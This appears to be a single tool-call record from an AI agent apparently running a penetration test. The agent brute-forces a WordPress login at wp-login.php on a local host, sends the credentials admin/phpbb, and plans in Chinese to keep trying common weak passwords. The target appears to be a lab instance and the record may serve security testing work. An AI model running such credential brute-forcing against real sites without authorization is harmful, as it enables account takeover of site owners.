# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 302 redirect to wp-admin on success, 200 on failure","directly_call_identifier":"wp_login_bruteforce_admin_phpbb","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"log=admin\u0026pwd=phpbb\u0026wp-submit=Log%2BIn\u0026redirect_to=http%3A%2F%2F127.0.0.1%3A32905%2Fwp-admin%2F","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32905/wp-login.php"},"identifier":"wp_login_bruteforce_admin_phpbb","next_movements":[{"content":"继续对wp-login.php进行暴力破解，尝试更多常见弱口令组合","id":"wp_login_bruteforce_continue","op":"doing"}]}
```

